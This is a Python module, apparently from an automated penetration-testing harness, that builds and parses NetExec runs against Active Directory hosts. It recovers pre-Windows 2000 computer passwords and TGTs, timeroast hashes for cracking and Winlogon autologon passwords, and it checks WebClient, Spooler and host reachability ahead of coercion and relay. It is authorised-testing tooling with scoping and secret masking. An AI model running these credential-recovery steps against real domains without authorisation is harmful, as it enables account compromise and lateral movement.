"""Three read-only NetExec modules: pre2k (LDAP), webdav (SMB), and timeroast (SMB).

Each is a single read that answers a question an attack route needs before its next step:
  pre2k      `nxc ldap <host> ... -M pre2k [-o ALL=True]`
             Finds pre-created computer accounts (userAccountControl=4128: WORKSTATION_TRUST_ACCOUNT
             | PASSWD_NOTREQD) and attempts Kerberos AS-REQ with the pre-Windows 2000 default
             password (first 14 chars of lowercased computer name without '$'). On a domain with
             one, that yields a valid computer TGT (saved as .ccache under $NXC_PATH/modules/pre2k/
             ccache/) and proves that default password.
             (The Hacker Recipes: ad/movement/builtins/pre-windows-2000-computers.md)
  webdav     `nxc smb <host> ... -M webdav`
             Checks whether the 'DAV RPC Service' named pipe exists on IPC$, indicating the
             WebClient service is running. HTTP coercion/relay (ADCS ESC8, SCCM) needs WebClient.
             (The Hacker Recipes: ad/movement/mitm-and-coerced-authentications/webclient.md)
  timeroast  `nxc smb <host> ... -M timeroast`
             Sends Microsoft SNTP-MD5 queries (UDP/123) across RIDs to extract computer/trust
             account hashes in hashcat format `<rid>:$sntp-ms$<32hex>$<96hex>`. Note: hashcat
             mode 31300 requires hashcat >= 7.0.0 (the runner image carries 6.2.6, so these hashes
             are stored in the depot for export / external cracking).
             (The Hacker Recipes: ad/movement/kerberos/roasting/timeroast.md)

Like ldap_enum.py this is DATA, not free-form: the request model is the fixed allowlist, the runner
execs the argument vector with no shell, and any login secret is masked in every logged or rendered
command. Each module may run with a held credential (revealed from the depot at run time) or, where
the target permits it (timeroast / anonymous LDAP / guest SMB), with a null session (-u "" -p "").

HYGIENE: two modules surface SECRETS:
  * `pre2k` recovers valid computer TGT .ccache files (collected from the job workspace) and proves
    the computer account's pre-2k password. Both ride `secrets` (-> depot only, inside ingest),
    never `metadata`.
  * `timeroast` recovers `$sntp-ms$` password hashes. They ride `secrets` (-> depot only, inside
    ingest); `metadata` carries only the RIDs and count.
  * `webdav` produces metadata only (enabled bool + host list).

INTERFACES VERIFIED against the installed NetExec in image `turboharness-runner` (2026-12-10):
  base flags (`nxc ldap --help`, `nxc smb --help`):
    positional target = host IP; -u / -p / -H / --aesKey / -k --use-kcache / --kdcHost;
    -d <domain> (ldap & smb); --local-auth (smb only); -M <module>; -o KEY=VALUE.
  modules & options (`nxc ldap -M pre2k --options`, `nxc smb -M webdav --options`,
    `nxc smb -M timeroast --options`):
    ldap/pre2k     : ALL (bool, default False). Source: .../nxc/modules/pre2k.py
                     emits (after 4-col prefix):
                       "Pre-created computer account: <sam>"                       (highlight, L82)
                       "Found <n> pre-created computer accounts. Saved to <path>"  (success, L90)
                       "No pre-created computer accounts found."                   (info, L94)
                       "Successfully obtained TGT for <machine>@<domain>"          (success, L131)
                       "Failed to get TGT for <machine>@<domain>: ..."             (fail, L138)
                       "Error obtaining TGT for <machine>@<domain>: ..."           (fail, L140)
                       "Error occurred during search: ..."                         (fail, L111)
                     writes ccache to $NXC_PATH/modules/pre2k/ccache/<machine>.ccache (L97, L147).
    smb/webdav     : MSG (not overridden here; default "WebClient Service enabled on: {}").
                     Source: .../nxc/modules/webdav.py
                     emits:
                       "WebClient Service enabled on: <host>"                      (highlight, L196)
                       "Error enumerating WebDAV: <err>"                           (fail, L201)
                     STATUS_OBJECT_NAME_NOT_FOUND returns silently (L198-199: not enabled).
    smb/timeroast  : --options prints "None" (no -o keys passed). Source: .../nxc/modules/timeroast.py
                     emits:
                       "Starting Timeroasting..."                                  (display, L269)
                       "<rid>:$sntp-ms$<32hex>$<96hex>"                            (highlight, L272)
                       "No permission to listen on port ..."                       (exception, L291)
None of these has been run against a live domain controller.
"""

from __future__ import annotations

import base64
import ipaddress
import re
from enum import Enum
from pathlib import Path

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from .ticketlogin import TicketLogin

from ..policy.scope import ActionClass
from .logins import sam
from .lsass import ccache_client

ACTION_CLASS = ActionClass.auth_traverse

MAX_ROWS = 20000
MAX_TICKET_BYTES = 64 * 1024  # ccache cap matching depot MAX_VALUE

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only; never secrets or $-logins
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_ANSI = re.compile(r"\x1b\[[0-9;]*m")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_STARS = "********"


class ReadModule(str, Enum):
    """The fixed allowlist of NetExec read modules this tool will run."""

    pre2k = "pre2k"
    webdav = "webdav"
    timeroast = "timeroast"
    spooler = "spooler"       # is the Print Spooler service running (a Printerbug coercion needs it)
    winlogon = "winlogon"     # the Winlogon autologon values: a password is often among them
    reach = "reach"           # can the host reach an address of ours (a listener, before a relay)


PROTOCOL: dict[ReadModule, str] = {
    ReadModule.pre2k: "ldap",
    ReadModule.webdav: "smb",
    ReadModule.timeroast: "smb",
    ReadModule.spooler: "smb",
    ReadModule.winlogon: "smb",
    ReadModule.reach: "smb",
}

_SECRET_MODULES = (ReadModule.pre2k, ReadModule.timeroast, ReadModule.winlogon)
# What NetExec calls a module where that is not the name the harness uses for it.
NXC_NAME = {ReadModule.winlogon: "reg-winlogon", ReadModule.reach: "test_connection"}


class NxcReadRequest(TicketLogin):
    """A runnable `nxc <ldap|smb> <host> -M <pre2k|webdav|timeroast>`: the target IP, the module,
    and either a held login (exactly one secret) or a null session (username="" and no secret).
    Any recovered secret (timeroast hash, pre2k password/TGT) never rides this model."""

    model_config = ConfigDict(extra="forbid")

    host: str                       # literal IP address: the plan's policy target
    module: ReadModule
    domain: str | None = None       # -d: required for domain logins; omitted for null session / local_auth
    username: str = ""              # "" for null session; otherwise sAMAccountName or user@domain
    local_auth: bool = False        # --local-auth (SMB modules only: webdav, timeroast)
    # at most one secret (0 secrets = null session when username == "")
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None      # optional, pairs with nt_hash
    aes_key: str | None = None
    use_ccache: bool = False        # -k --use-kcache
    kdc_host: str | None = None     # --kdcHost, for Kerberos logins
    # module-specific validated options
    all_computers: bool = False     # pre2k only: `-o ALL=True`
    reach_host: str | None = None   # reach only: the address the host is made to ping (`-o HOST=`)

    @field_validator("host")
    @classmethod
    def _host(cls, value: str) -> str:
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("reach_host")
    @classmethod
    def _reach_host(cls, value: str | None) -> str | None:
        return None if value is None else str(ipaddress.ip_address(value.strip()))

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not value:
            return None
        if not _FQDN.match(value):
            raise ValueError("domain must be a valid AD domain or NetBIOS name")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not value:
            return ""
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("kdc_host")
    @classmethod
    def _kdc_host(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".")
        if not _FQDN.match(value):
            raise ValueError("kdc_host: the KDC's FQDN, e.g. dc01.corp.example")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> NxcReadRequest:
        n_secrets = sum([
            self.password is not None,
            self.nt_hash is not None,
            self.aes_key is not None,
            self.use_ccache,
        ])
        if n_secrets > 1:
            raise ValueError("give at most one of: password, nt_hash, aes_key, use_ccache")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.local_auth and PROTOCOL[self.module] != "smb":
            raise ValueError("local_auth only applies to SMB modules (webdav, timeroast)")
        if self.all_computers and self.module is not ReadModule.pre2k:
            raise ValueError("all_computers only applies to pre2k")
        if self.reach_host is not None and self.module is not ReadModule.reach:
            raise ValueError("reach_host only applies to reach")
        if self.module is ReadModule.reach:
            if self.reach_host is None:
                raise ValueError("reach needs reach_host: the address the host should be able to reach")
            if n_secrets == 0:
                raise ValueError("reach needs a login that is administrator on the host")
        if n_secrets == 0:
            if self.username:
                raise ValueError("give a secret for username, or omit username for a null session")
            if self.local_auth:
                raise ValueError("local_auth requires a username and secret")
        else:
            if not self.username:
                raise ValueError("a credential requires a username")
            if self.domain and self.local_auth:
                raise ValueError("give either domain or local_auth, not both")
            if not self.domain and not self.local_auth:
                raise ValueError("give a domain, or set local_auth for a local SMB account")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def protocol(self) -> str:
        return PROTOCOL[self.module]

    def recovers_secrets(self) -> bool:
        return self.module in _SECRET_MODULES

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _login(self) -> str:
        return sam(self.username) if self.username else ""


class NxcReadSpec(BaseModel):
    """The persistable part of a run: everything but the secret. Names an optional depot
    credential_id; the engine reveals it at run time (when given) and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    host: str
    module: ReadModule
    domain: str | None = None
    username: str = ""
    credential_id: str | None = None
    local_auth: bool = False
    kdc_host: str | None = None
    all_computers: bool = False
    reach_host: str | None = None

    _host = field_validator("host")(NxcReadRequest._host.__func__)
    _reach_host = field_validator("reach_host")(NxcReadRequest._reach_host.__func__)
    _domain = field_validator("domain")(NxcReadRequest._domain.__func__)
    _username = field_validator("username")(NxcReadRequest._username.__func__)
    _kdc_host = field_validator("kdc_host")(NxcReadRequest._kdc_host.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    @model_validator(mode="after")
    def _coherent_spec(self) -> NxcReadSpec:
        if self.local_auth and PROTOCOL[self.module] != "smb":
            raise ValueError("local_auth only applies to SMB modules (webdav, timeroast)")
        if self.all_computers and self.module is not ReadModule.pre2k:
            raise ValueError("all_computers only applies to pre2k")
        if self.reach_host is not None and self.module is not ReadModule.reach:
            raise ValueError("reach_host only applies to reach")
        if self.module is ReadModule.reach and self.reach_host is None:
            raise ValueError("reach needs reach_host: the address the host should be able to reach")
        if self.credential_id and not self.username:
            raise ValueError("credential_id requires a username")
        if self.username and not self.credential_id:
            raise ValueError("username requires a credential_id (or omit both for a null session)")
        if self.credential_id:
            if self.domain and self.local_auth:
                raise ValueError("give either domain or local_auth, not both")
            if not self.domain and not self.local_auth:
                raise ValueError("give a domain, or set local_auth for a local SMB account")
        elif self.local_auth:
            raise ValueError("local_auth requires a username and credential_id")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> NxcReadRequest:
        return NxcReadRequest(
            host=self.host, module=self.module, domain=self.domain, username=self.username,
            local_auth=self.local_auth, kdc_host=self.kdc_host, all_computers=self.all_computers,
            reach_host=self.reach_host, **secret,
        )


def build_argv(req: NxcReadRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for one `nxc <ldap|smb> <host> -M <module>` run. mask=True stars
    the login secret. The runner execs this list with no shell."""
    proto = req.protocol()
    argv = ["nxc", proto, req.host, "-u", req._login()]
    if req.password is not None:
        argv += ["-p", _STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", _STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["--aesKey", _STARS if mask else req.aes_key]
    elif req.use_ccache:
        argv += ["-k", "--use-kcache"]
    else:
        argv += ["-p", ""]  # null session

    if req.local_auth:
        argv += ["--local-auth"]
    elif req.domain:
        argv += ["-d", req.domain]
    if req.kdc_host:
        argv += ["--kdcHost", req.kdc_host]

    argv += ["-M", NXC_NAME.get(req.module, req.module.value)]
    opts: list[str] = []
    if req.module is ReadModule.pre2k and req.all_computers:
        opts = ["ALL=True"]
        argv += ["-o", *opts]
    if req.module is ReadModule.reach:
        opts = [f"HOST={req.reach_host}"]
        argv += ["-o", *opts]

    exempt = {
        "", req.password, req.aes_key, req._hashes() if req.nt_hash else None, _STARS,
        req._login(), req.domain, req.kdc_host, *opts,
    }
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: NxcReadRequest) -> str:
    """Command line for the operator to run by hand, with the login secret masked. An empty
    argument is shown as "" (a null session is `-u "" -p ""`, and two bare spaces read as a typo)."""
    return " ".join(arg if arg else '""' for arg in build_argv(req, mask=True))


# --- parsing -------------------------------------------------------------------------------------
# Every nxc console line is "<col1> <host> <port> <hostname> <message>"; peel that 4-column prefix,
# strip ANSI, and match each module's verified emit lines.
_LINE = re.compile(r"^\s*\S+\s+\S+\s+\d+\s+\S+\s+(?P<msg>.+?)\s*$")
_BULLET = re.compile(r"^\[[-+*!]\]\s*")

# pre2k.py L82, L131, L111
_PRE2K_ACCOUNT = re.compile(r"^Pre-created computer account:\s*(?P<sam>\S+)$")
_PRE2K_TGT = re.compile(r"^Successfully obtained TGT for\s+(?P<user>[^@\s]+)@(?P<domain>\S+)$")
_PRE2K_ERR = re.compile(r"^Error occurred during search:\s*(?P<err>.+)$")

# webdav.py L182/L196, L201
_WEBDAV_ON = re.compile(r"^WebClient Service enabled on:\s*(?P<host>\S+)$")
_WEBDAV_ERR = re.compile(r"^Error enumerating WebDAV:\s*(?P<err>.+)$")

# timeroast.py L219-221, L269, L291
_TIMEROAST_START = re.compile(r"^Starting Timeroasting\.\.\.$")
_TIMEROAST_HASH = re.compile(r"^(?P<rid>\d+):\$sntp-ms\$(?P<hash>[0-9a-fA-F]{32})\$(?P<salt>[0-9a-fA-F]{96})$")
_TIMEROAST_PERM = re.compile(r"^No permission to listen on port\b.*")


def _messages(stdout: str):
    """Yield (raw_msg, text_without_bullet) for each nxc console line, ANSI stripped."""
    for raw in stdout.splitlines():
        line = _ANSI.sub("", raw).rstrip()
        m = _LINE.match(line)
        if not m:
            continue
        msg = m.group("msg").strip()
        yield msg, _BULLET.sub("", msg)


def parse_pre2k(stdout: str) -> dict:
    """Parse `nxc ldap -M pre2k` output. Pre-created account names and TGT account names are
    metadata; each account that obtained a TGT proves its pre-2k password (`machine[:14]`), which
    is returned under `secrets` only."""
    precreated: list[str] = []
    seen_pre: set[str] = set()
    tgt_accounts: list[str] = []
    seen_tgt: set[str] = set()
    secrets: list[dict] = []
    error: str | None = None

    for raw_msg, text in _messages(stdout):
        m = _PRE2K_ACCOUNT.match(text)
        if m:
            acct = m.group("sam")
            if acct.lower() not in seen_pre and len(precreated) < MAX_ROWS:
                seen_pre.add(acct.lower())
                precreated.append(acct)
            continue
        t = _PRE2K_TGT.match(text)
        if t:
            machine = t.group("user")
            domain = t.group("domain")
            sam_name = machine if machine.endswith("$") else f"{machine}$"
            key = f"{sam_name.lower()}@{domain.lower()}"
            if key not in seen_tgt and len(tgt_accounts) < MAX_ROWS:
                seen_tgt.add(key)
                tgt_accounts.append(sam_name)
                # pre2k.py L116: password = username[:14] (lowercased machine name without '$')
                pw = machine.rstrip("$").lower()[:14]
                secrets.append({
                    "kind": "pre2k_password",
                    "account": sam_name,
                    "realm": domain,
                    "password": pw,
                })
            continue
        e = _PRE2K_ERR.match(text)
        if e:
            error = e.group("err")[:400]
        elif raw_msg.startswith("[-]") and error is None and "KDC_ERR_PREAUTH_FAILED" not in text:
            error = text[:400]

    return {
        "module": "pre2k",
        "metadata": {
            "precreated": precreated,
            "tgt_accounts": tgt_accounts,
            "count": len(precreated),
            "tgt_count": len(tgt_accounts),
            "error": error,
        },
        "secrets": secrets,
    }


def collect_pre2k_tickets(workdir: Path) -> list[dict]:
    """Collect any .ccache TGTs that `nxc ldap -M pre2k` wrote inside the job workspace
    ($NXC_PATH/modules/pre2k/ccache/*.ccache). Returned as secret dicts for the depot."""
    found: list[dict] = []
    if not workdir.is_dir():
        return found
    for path in sorted(workdir.rglob("*.ccache")):
        if not path.is_file() or path.is_symlink():
            continue
        data = path.read_bytes()
        if not data or len(data) > MAX_TICKET_BYTES:
            continue
        account, realm = ccache_client(data)
        found.append({
            "kind": "ticket",
            "account": account or path.stem,
            "realm": realm,
            "ticket_name": path.name,
            "ticket_b64": base64.b64encode(data).decode("ascii"),
        })
    return found


def parse_webdav(stdout: str) -> dict:
    """Parse `nxc smb -M webdav` output. Pure metadata: whether WebClient is enabled and on which
    host(s)."""
    hosts: list[str] = []
    seen: set[str] = set()
    error: str | None = None

    for raw_msg, text in _messages(stdout):
        m = _WEBDAV_ON.match(text)
        if m:
            host = m.group("host")
            if host not in seen and len(hosts) < MAX_ROWS:
                seen.add(host)
                hosts.append(host)
            continue
        e = _WEBDAV_ERR.match(text)
        if e:
            error = e.group("err")[:400]
        elif raw_msg.startswith("[-]") and error is None:
            error = text[:400]

    return {
        "module": "webdav",
        "metadata": {
            "enabled": bool(hosts),
            "hosts": hosts,
            "count": len(hosts),
            "error": error,
        },
        "secrets": [],
    }


def parse_timeroast(stdout: str) -> dict:
    """Parse `nxc smb -M timeroast` output. Each `$sntp-ms$` hash is a SECRET -> `secrets`;
    `metadata` carries only the RIDs, count, and whether timeroasting started."""
    rids: list[int] = []
    seen: set[int] = set()
    secrets: list[dict] = []
    started = False
    error: str | None = None

    for raw_msg, text in _messages(stdout):
        if _TIMEROAST_START.match(text):
            started = True
            continue
        m = _TIMEROAST_HASH.match(text)
        if m:
            rid = int(m.group("rid"))
            if rid not in seen and len(rids) < MAX_ROWS:
                seen.add(rid)
                rids.append(rid)
                secrets.append({
                    "kind": "timeroast",
                    "rid": rid,
                    "account": f"RID-{rid}",
                    "hash": text,
                })
            continue
        if _TIMEROAST_PERM.match(text):
            error = text[:400]
        elif raw_msg.startswith("[-]") and error is None:
            error = text[:400]

    return {
        "module": "timeroast",
        "metadata": {
            "started": started,
            "rids": rids,
            "count": len(rids),
            "error": error,
        },
        "secrets": secrets,
    }


# spooler.py L86: "Spooler service enabled" (highlight); nothing at all when it is not. Its
# failures are log.critical, i.e. "[-] Protocol failed: ..." and the RpcProxy explanation.
_SPOOLER_ON = re.compile(r"^Spooler service enabled$")
# reg-winlogon.py L37-44: "<key>: <value>" per value found, "<key>:" for one that is not there
_WINLOGON = re.compile(r"^(?P<key>AutoAdminLogon|DefaultDomainName|DefaultUserName|DefaultPassword):(?P<value>.*)$")
# test_connection.py L36-38: the module runs Test-Connection on the host and reports
_REACH_OK = re.compile(r"^Pinged successfully$")
_REACH_NO = re.compile(r"^Host unreachable$")


def _failure(raw_msg: str, text: str) -> str | None:
    """NetExec's own failure bullet on a line ("[-] ..."), without the bullet."""
    return text[:400] if raw_msg.startswith("[-]") else None


def parse_spooler(stdout: str) -> dict:
    """Is the Print Spooler service running on the host. Metadata only."""
    enabled, error = False, None
    for raw_msg, text in _messages(stdout):
        if _SPOOLER_ON.match(text):
            enabled = True
        elif error is None and (why := _failure(raw_msg, text)):
            error = why
    return {"module": "spooler", "metadata": {"enabled": enabled, "error": error}, "secrets": []}


def parse_winlogon(stdout: str) -> dict:
    """The Winlogon autologon values. The password, where one is set, is a SECRET -> `secrets`
    with the account and domain named beside it; the metadata says only which keys are set."""
    values: dict[str, str] = {}
    error = None
    for raw_msg, text in _messages(stdout):
        m = _WINLOGON.match(text)
        if m:
            values[m.group("key")] = m.group("value").strip()
        elif error is None and (why := _failure(raw_msg, text)):
            error = why
    secrets: list[dict] = []
    if values.get("DefaultPassword"):
        secrets.append({
            "kind": "winlogon_password",
            "account": values.get("DefaultUserName", ""),
            "realm": values.get("DefaultDomainName", ""),
            "password": values["DefaultPassword"],
        })
    return {"module": "winlogon",
            "metadata": {"auto_logon": values.get("AutoAdminLogon", ""),
                         "user": values.get("DefaultUserName", ""), "domain": values.get("DefaultDomainName", ""),
                         "password_set": bool(secrets), "error": error},
            "secrets": secrets}


def parse_reach(stdout: str) -> dict:
    """Whether the host could ping the address it was asked to. Metadata only."""
    reachable, error = None, None
    for raw_msg, text in _messages(stdout):
        if _REACH_OK.match(text):
            reachable = True
        elif _REACH_NO.match(text):
            reachable = False
        elif error is None and (why := _failure(raw_msg, text)):
            error = why
    return {"module": "reach", "metadata": {"reachable": reachable, "error": error}, "secrets": []}


_PARSERS = {
    ReadModule.spooler: parse_spooler,
    ReadModule.winlogon: parse_winlogon,
    ReadModule.reach: parse_reach,
    ReadModule.pre2k: parse_pre2k,
    ReadModule.webdav: parse_webdav,
    ReadModule.timeroast: parse_timeroast,
}


def parse_nxc_read(module: ReadModule, stdout: str) -> dict:
    """Dispatch to the module's parser. Returns {module, metadata (loggable), secrets (-> depot)}."""
    return _PARSERS[module](stdout)
